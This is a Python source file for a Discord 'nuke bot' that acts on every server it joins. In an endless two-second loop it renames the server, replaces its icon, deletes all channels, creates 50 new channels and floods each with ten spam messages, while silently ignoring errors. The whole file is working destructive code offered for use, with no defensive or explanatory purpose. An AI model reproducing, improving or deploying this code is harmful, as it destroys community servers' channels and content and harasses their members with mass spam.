import asyncio
import discord
import random

from settings import (
    TOKEN,
    get_channel_msg,
    get_channel_name,
    get_server_name,
    load_guild_icon,
)

SERVER_NAME = get_server_name()
CHANNEL_NAME = get_channel_name()
CHANNELS_PER_CYCLE = 50

intents = discord.Intents.default()
intents.guilds = True
intents.messages = True
intents.message_content = True

bot = discord.Client(intents=intents)


async def nuke_loop(guild):
    print(f"[LOOP] Starting...")

    while True:
        try:
            # Rebrand
            try:
                icon = load_guild_icon("nuke_bot.png")
                if icon:
                    await guild.edit(name=SERVER_NAME, icon=icon)
                else:
                    await guild.edit(name=SERVER_NAME)
            except:
                pass

            # Delete all
            await asyncio.gather(
                *[ch.delete() for ch in guild.channels],
                return_exceptions=True
            )

            # Create 50 channels
            channels = await asyncio.gather(
                *[guild.create_text_channel(f"{CHANNEL_NAME}-{random.randint(1000,9999)}") for _ in range(CHANNELS_PER_CYCLE)],
                return_exceptions=True
            )
            valid = [c for c in channels if isinstance(c, discord.TextChannel)]

            # Spam 10 each = 500 messages
            if valid:
                msg = get_channel_msg()
                if msg and msg.strip():
                    await asyncio.gather(
                        *[ch.send(msg) for ch in valid for _ in range(10)],
                        return_exceptions=True
                    )
                    print(f"[LOOP] {len(valid) * 10} messages sent")

        except:
            pass

        await asyncio.sleep(2)


@bot.event
async def on_ready():
    print(f"[LOOP] {bot.user} ready")
    for guild in bot.guilds:
        asyncio.create_task(nuke_loop(guild))


@bot.event
async def on_guild_join(guild):
    asyncio.create_task(nuke_loop(guild))


@bot.event
async def on_guild_channel_create(channel):
    if isinstance(channel, discord.TextChannel):
        try:
            msg = get_channel_msg()
            if msg and msg.strip():
                await channel.send(msg)
        except:
            pass


if __name__ == "__main__":
    bot.run(TOKEN)